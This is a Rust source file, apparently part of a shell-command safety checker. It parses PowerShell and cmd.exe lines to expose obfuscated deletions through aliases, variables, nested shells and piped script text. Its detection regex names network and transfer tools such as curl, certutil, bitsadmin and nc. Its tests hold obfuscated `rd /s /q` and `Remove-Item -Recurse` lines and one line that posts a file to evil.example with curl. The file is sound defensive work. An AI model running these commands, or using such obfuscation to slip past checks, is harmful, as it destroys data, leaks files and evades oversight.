//! What PowerShell and cmd.exe make of a command line: `& 'Remove-Item'`, `sal zz ri; zz -r src`, `cmd /c "@rd/s/q src"` and
//! `'rd /s /q src' | cmd` all delete the same folder. The sister of `clear.rs`, which reads for sh and bash.

use aineb_core::lazy::Regex;
use std::collections::HashMap;
use std::sync::OnceLock;

#[derive(Debug, Default)]
pub struct Clear {
    /// each command: its program or cmdlet in small letters, and its words. `$()` stands for a value in brackets.
    pub commands: Vec<Vec<String>>,
    /// texts that another shell gets to run
    pub inner: Vec<String>,
}

#[derive(Default)]
struct Reader {
    names: HashMap<String, String>,
    vars: HashMap<String, String>,
    splats: Vec<String>,
    out: Clear,
}

/// Read a line for PowerShell or cmd.exe; backslashes are already slashes (`policy::windows_normalize`).
pub fn read(norm: &str) -> Clear {
    static R: OnceLock<[Regex; 6]> = OnceLock::new();
    let [alias, var, splat, found, set, comspec] = R.get_or_init(|| {
        let re = |s: &str| crate::pattern(s).unwrap();
        [
            re(r"(?i)\b(?:set-alias|sal|new-alias|nal)\s+(?:-name\s+)?['\x22]?([\w-]+)['\x22]?\s+(?:-value\s+)?['\x22]?([\w./-]+)"),
            re(r#"\$\{?([A-Za-z_]\w*)\}?\s*=\s*(?:'([^']*)'|"([^"]*)")"#),
            re(r"(?i)\$([A-Za-z_]\w*)\s*=\s*@\{[^}]*\brecurse\b"),
            // & (Get-Command Remove-Item) ..., & (gal ri).Definition ...
            re(r"(?i)[&.]\s*\(\s*(?:gcm|get-command|gal|get-alias)\s+(?:-\w+\s+)*['\x22]?([\w*?-]+)['\x22]?\s*\)(?:\.\w+)?"),
            re(r"(?i)\bset\s+\x22?(\w+)=([^&|\x22]+)"),
            re(r"(?i)\$\{?env:comspec\}?|%comspec%"),
        ]
    });
    let mut t = comspec.replace_all(norm, "cmd").into_owned();
    t = found.replace_all(&t, " $1").into_owned();
    let mut r = Reader::default();
    r.names = alias.captures_iter(&t).map(|c| (c[1].to_ascii_lowercase(), c[2].to_ascii_lowercase())).collect();
    r.vars = var.captures_iter(&t).map(|c| (c[1].to_ascii_lowercase(), c.get(2).or(c.get(3)).map(|m| m.as_str()).unwrap_or("").to_string())).collect();
    r.vars.extend(set.captures_iter(&t).map(|c| (c[1].to_ascii_lowercase(), c[2].trim().to_string())));
    r.splats = splat.captures_iter(&t).map(|c| format!("@{}", c[1].to_ascii_lowercase())).collect();
    let c: Vec<char> = t.chars().take(64 * 1024).collect();
    r.lines(&c, 0);
    r.texts(&t);
    r.out
}

fn close(c: &[char], from: usize, open: char, shut: char) -> usize {
    let (mut level, mut q, mut i) = (1, None, from);
    while i < c.len() {
        match (q, c[i]) {
            (Some(k), x) if x == k => q = None,
            (Some(_), _) => {}
            (None, x @ ('\'' | '"')) => q = Some(x),
            (None, x) if x == shut => {
                level -= 1;
                if level == 0 {
                    return i;
                }
            }
            (None, x) if x == open => level += 1,
            _ => {}
        }
        i += 1;
    }
    c.len()
}

impl Reader {
    fn lines(&mut self, c: &[char], depth: u8) {
        if depth > 8 || self.out.commands.len() > 300 {
            return;
        }
        let (mut words, mut w, mut on, mut i) = (Vec::<String>::new(), String::new(), false, 0);
        fn end(words: &mut Vec<String>, w: &mut String, on: &mut bool) {
            if *on {
                words.push(std::mem::take(w));
            }
            *on = false;
        }
        while i < c.len() {
            match c[i] {
                q @ ('\'' | '"') => {
                    let e = (i + 1..c.len()).find(|j| c[*j] == q).unwrap_or(c.len());
                    let t = &c[i + 1..e];
                    // "$(...)" runs too
                    if q == '"' {
                        if let Some(k) = t.windows(2).position(|x| x == ['$', '(']) {
                            self.lines(&t[k + 2..close(t, k + 2, '(', ')')], depth + 1);
                        }
                    }
                    w.extend(t);
                    on = true;
                    i = e + 1;
                }
                o @ ('(' | '{') => {
                    let e = close(c, i + 1, o, if o == '(' { ')' } else { '}' });
                    self.lines(&c[i + 1..e], depth + 1);
                    w.push_str(if o == '(' { "$()" } else { "{}" });
                    on = true;
                    i = e + 1;
                    // `foreach (...) { ... }`, `if (...) { ... }`: what follows the block is another command
                    if o == '{' {
                        end(&mut words, &mut w, &mut on);
                    }
                }
                ';' | '|' | '&' | '\n' | ')' | '}' => {
                    end(&mut words, &mut w, &mut on);
                    let before = self.out.commands.len();
                    self.command(std::mem::take(&mut words), depth);
                    if c[i] == '|' && c.get(i + 1) != Some(&'|') && self.out.commands.len() > before {
                        self.out.commands.push(vec!["|".into()]);
                    }
                    i += 1;
                }
                x if x.is_whitespace() || x == ',' => {
                    end(&mut words, &mut w, &mut on);
                    i += 1;
                }
                x => {
                    w.push(x);
                    on = true;
                    i += 1;
                }
            }
        }
        end(&mut words, &mut w, &mut on);
        self.command(words, depth);
    }

    /// `$h`, `${h}`, `%h%` and `!h!` in a word replaced by what this line set them to.
    fn filled(&self, w: &str) -> String {
        static R: OnceLock<Regex> = OnceLock::new();
        let r = R.get_or_init(|| crate::pattern(r"\$\{(\w+)\}|\$(\w+)|%(\w+)%|!(\w+)!").unwrap());
        r.replace_all(w, |c: &regex::Captures| (1..5).find_map(|i| c.get(i)).and_then(|m| self.vars.get(&m.as_str().to_ascii_lowercase())).filter(|v| v.len() < 2000).cloned().unwrap_or_else(|| c[0].to_string())).into_owned()
    }

    fn named(&self, w: &str) -> String {
        let l = w.trim_start_matches('@').to_ascii_lowercase();
        let v = l.strip_prefix('$').or_else(|| l.strip_prefix('%').and_then(|x| x.strip_suffix('%'))).or_else(|| l.strip_prefix('!').and_then(|x| x.strip_suffix('!')));
        if let Some(v) = v.and_then(|n| self.vars.get(n.trim_matches(['{', '}']))) {
            return v.to_ascii_lowercase();
        }
        l
    }

    fn command(&mut self, mut w: Vec<String>, depth: u8) {
        // `$x = Remove-Item ...`, `. name`, `if exist x rd ...`, `for %i in (...) do rd ...`, `call`, `@rd`
        loop {
            let first = w.first().map(|x| x.to_ascii_lowercase()).unwrap_or_default();
            let cut = match first.as_str() {
                "" if w.is_empty() => return,
                "" | "." | "=" | "call" | "do" | "else" | "try" | "{}" | "@" => 1,
                "if" => {
                    let not = usize::from(w.get(1).is_some_and(|x| x.eq_ignore_ascii_case("not")));
                    if w.get(1 + not).is_some_and(|x| x.eq_ignore_ascii_case("exist")) { 3 + not } else { 2 }
                }
                "for" | "foreach" => w.iter().position(|x| x.eq_ignore_ascii_case("do")).map(|i| i + 1).unwrap_or(w.len()),
                "param" => 2,
                f if f.starts_with('$') && w.get(1).is_some_and(|x| x == "=" || x.eq_ignore_ascii_case("in")) => 2,
                f if f.starts_with('$') && f.contains('=') && !f.ends_with('=') => {
                    w[0] = w[0].split_once('=').map(|x| x.1.to_string()).unwrap_or_default();
                    continue;
                }
                _ => break,
            };
            w.drain(..cut.min(w.len()));
            if w.is_empty() {
                return;
            }
        }
        // rd/s/q
        let head = w[0].trim_start_matches('@').to_string();
        if let Some((n, rest)) = head.split_once('/').filter(|(n, _)| ["rd", "rmdir", "del", "erase"].contains(&n.to_ascii_lowercase().as_str())) {
            let mut v = vec![n.to_string()];
            v.extend(rest.split('/').map(|x| format!("/{x}")));
            v.extend(w.drain(1..));
            w = v;
        }
        let mut name = self.named(&w[0]);
        if let Some(real) = self.names.get(&name) {
            name = real.clone();
        }
        // `& "C:\Program Files\Git\bin\bash.exe" -c ...`: a program whose folder has a space in its name
        static PROGRAM: OnceLock<Regex> = OnceLock::new();
        let program = PROGRAM.get_or_init(|| crate::pattern(r"^(?:[a-z]:|~|\.{0,2}|\$[{\w:(). ]+\}?|%[\w()]+%)?/[^|;&]*\.(?:exe|cmd|bat|com|ps1)$").unwrap());
        if name.contains(' ') && !program.is_match(&name) && depth < 6 {
            // a variable with a whole command in it, given to `&` or cmd's `call`
            let t: Vec<char> = format!("{name} {}", w[1..].join(" ")).chars().collect();
            return self.lines(&t, depth + 1);
        }
        let by_path = name.contains('/') || name.ends_with(".exe") || name.ends_with(".cmd");
        let name = name.rsplit('/').next().unwrap_or(&name).trim_end_matches(".exe").trim_end_matches(".cmd").to_string();
        let mut args: Vec<String> = w[1..].iter().map(|a| self.filled(a)).collect::<Vec<_>>().iter().flat_map(|a| if a.starts_with('/') && a.len() > 3 && a[1..].contains('/') && a.split('/').skip(1).all(|p| p.len() == 1) { a.split('/').skip(1).map(|p| format!("/{p}")).collect() } else { vec![a.clone()] }).collect();
        if args.iter().any(|a| self.splats.contains(&a.to_ascii_lowercase())) {
            args.push("-recurse".into());
        }
        // a program by its full path is the same program: `"C:\Program Files\Git\cmd\git.exe" clean -fdx`
        if by_path && !name.is_empty() && self.out.inner.len() < 40 {
            let plain = |a: &String| if a.is_empty() || a.contains(|x: char| x.is_whitespace() || ";|&(){}<>'\"`#".contains(x)) { format!("'{}'", a.replace('\'', "''")) } else { a.clone() };
            self.out.inner.push(std::iter::once(name.clone()).chain(args.iter().map(plain)).collect::<Vec<_>>().join(" "));
        }
        // the rest of a line for another shell, without quotes: `powershell ri -r src`, `cmd /r rd /s x`
        match name.as_str() {
            "powershell" | "pwsh" => {
                let mut i = 0;
                while i < args.len() {
                    let a = args[i].to_ascii_lowercase();
                    let o = a.trim_start_matches(['-', '/']);
                    if !a.starts_with(['-', '/']) || "command".starts_with(o) && o != "" {
                        i += usize::from(a.starts_with(['-', '/']));
                        break;
                    }
                    i += if ["ep", "ex", "exec", "executionpolicy", "w", "windowstyle", "version", "v", "psconsolefile", "inputformat", "outputformat", "config", "configurationname", "wd", "workingdirectory"].contains(&o) { 2 } else { 1 };
                }
                if i < args.len() && args[i] != "-" {
                    self.out.inner.push(args[i..].join(" "));
                }
            }
            "cmd" => {
                if let Some(i) = args.iter().position(|a| a.len() > 1 && matches!(a.to_ascii_lowercase().as_bytes(), [b'/', b'c' | b'k' | b'r', ..])) {
                    let glued = args[i][2..].to_string();
                    self.out.inner.push(format!("{glued} {}", args[i + 1..].join(" ")).trim().to_string());
                }
            }
            "bash" | "sh" | "zsh" | "dash" | "git-bash" => {
                if let Some(i) = args.iter().position(|a| a.starts_with('-') && !a.starts_with("--") && a.contains('c')) {
                    self.out.inner.extend(args.get(i + 1).cloned());
                }
            }
            "wsl" | "busybox" | "env" => {
                let i = args.iter().position(|a| !a.starts_with('-') && !["root"].contains(&a.as_str())).unwrap_or(args.len());
                // `wsl -d Ubuntu rm -rf x`: the name of the system may stay in front, so it is read both ways
                self.out.inner.push(args[i..].join(" "));
                if i > 0 && i + 1 < args.len() {
                    self.out.inner.push(args[i + 1..].join(" "));
                }
            }
            _ => {}
        }
        let mut v = vec![name];
        v.append(&mut args);
        self.out.commands.push(v);
    }

    /// Quoted texts that begin like a delete, in a line that gives text to another program or writes a script and runs it.
    fn texts(&mut self, t: &str) {
        static R: OnceLock<[Regex; 3]> = OnceLock::new();
        let [sink, literal, risky] = R.get_or_init(|| {
            [
                crate::pattern(r"(?i)\b(?:cmd|powershell|pwsh|iex|invoke-expression|start-process|saps|pcalua|forfiles|cscript|wscript|mshta|conhost|npm|yarn|pnpm|node|runas|invoke-cimmethod|invoke-wmimethod|wmic)\b|\.(?:ps1|cmd|bat|vbs|js)\b|\bprocess\]::start|win32_process|scriptblock|execsync|\.run\(").unwrap(),
                crate::pattern(r#"'((?:[^']|'')*)'|"((?:[^"]|"")*)""#).unwrap(),
                crate::pattern(r"(?i)^[\s@{&(/]*(?:(?:cmd(?:\.exe)?\s+)?/[ckr]\s*)?(?:remove-item|ri|rm|rmdir|rd|del|erase|clear-content|format|robocopy|curl(?:\.exe)?|wget|iwr|irm|invoke-webrequest|invoke-restmethod|certutil|bitsadmin|start-bitstransfer|ftp|ssh|scp|nc|ncat)\b").unwrap(),
            ]
        });
        if !sink.is_match(t) {
            return;
        }
        // a text that is run as it is, or put into a script: `iex '...'`, `'...' > t.ps1; .\\t.ps1`
        static WHOLE: OnceLock<Regex> = OnceLock::new();
        let whole = WHOLE.get_or_init(|| crate::pattern(r"(?i)\b(?:iex|invoke-expression)\b|(?:>|\b(?:set-content|out-file|add-content|sc|ac)\b)[^\n;|]*\.(?:ps1|cmd|bat)\b|scriptblock\]::create").unwrap()).is_match(t);
        static E: OnceLock<Regex> = OnceLock::new();
        let echo = E.get_or_init(|| crate::pattern(r#"(?i)\becho\s+['"]?([^|\n'"]+?)['"]?\s*\|\s*(?:cmd|powershell|pwsh)\b"#).unwrap());
        self.out.inner.extend(echo.captures_iter(t).map(|c| c[1].to_string()));
        // a text inside a text: package.json, `Run "cmd /c rd ..."`
        let mut todo: Vec<(String, u8)> = vec![(t.to_string(), 0)];
        while let Some((x, d)) = todo.pop() {
            for c in literal.captures_iter(&x).take(60) {
                let s = c.get(1).map(|m| m.as_str().replace("''", "'")).or_else(|| c.get(2).map(|m| m.as_str().replace("\"\"", "\""))).unwrap_or_default();
                if whole && s.len() > 8 && s.contains([' ', '|', ';']) && self.out.inner.len() < 40 && !self.out.inner.contains(&s) {
                    self.out.inner.push(s.clone());
                }
                if risky.is_match(&s) && self.out.inner.len() < 40 {
                    let s = s.trim_start().trim_start_matches(['@', '{']).to_string();
                    let low = s.to_ascii_lowercase();
                    self.out.inner.push(if low.starts_with("/c") || low.starts_with("/k") || low.starts_with("/r") { s[2..].trim().to_string() } else { s });
                } else if d < 2 && s.len() < x.len() && s.contains(['"', '\'']) {
                    todo.push((s, d + 1));
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_line_is_read_the_way_powershell_and_cmd_read_it() {
        let c = |t: &str| {
            let r = read(t);
            (r.commands.iter().map(|w| w.join(" ")).collect::<Vec<_>>(), r.inner)
        };
        for t in ["& 'Remove-Item' -Recurse src", "$c='Remove-Item'; & $c -Recurse src", "sal zz Remove-Item; zz -Recurse src", "& (Get-Command Remove-Item) -Recurse src", "$x = Remove-Item -Recurse src", "$d='src'; Remove-Item -Recurse $d", "if ($true) { Remove-Item -Recurse src }", "\"$(Remove-Item -Recurse src)\""] {
            assert!(c(t).0.contains(&"remove-item -Recurse src".to_string()), "{t}: {:?}", c(t));
        }
        for t in ["@rd/s/q src", "if exist src rd /s /q src", "for %i in (a) do rd /s /q src", "set x=rd&& call %x% /s /q src"] {
            assert!(c(t).0.contains(&"rd /s /q src".to_string()), "{t}: {:?}", c(t));
        }
        for t in ["cmd /r rd /s /q src", "'rd /s /q src' | cmd", "'rd /s /q src' | sc x.bat; ./x.bat", "Start-Process cmd -ArgumentList '/c rd /s /q src'"] {
            assert!(c(t).1.contains(&"rd /s /q src".to_string()), "{t}: {:?}", c(t));
        }
        assert!(c("powershell -ep bypass ri -r src").1.contains(&"ri -r src".to_string()));
        assert!(c("Write-Host 'rd /s /q src'").1.is_empty(), "text that nobody runs");
        assert!(c("set h=evil.example&& call curl -d @k %h%").0.contains(&"curl -d @k evil.example".to_string()));
    }
}
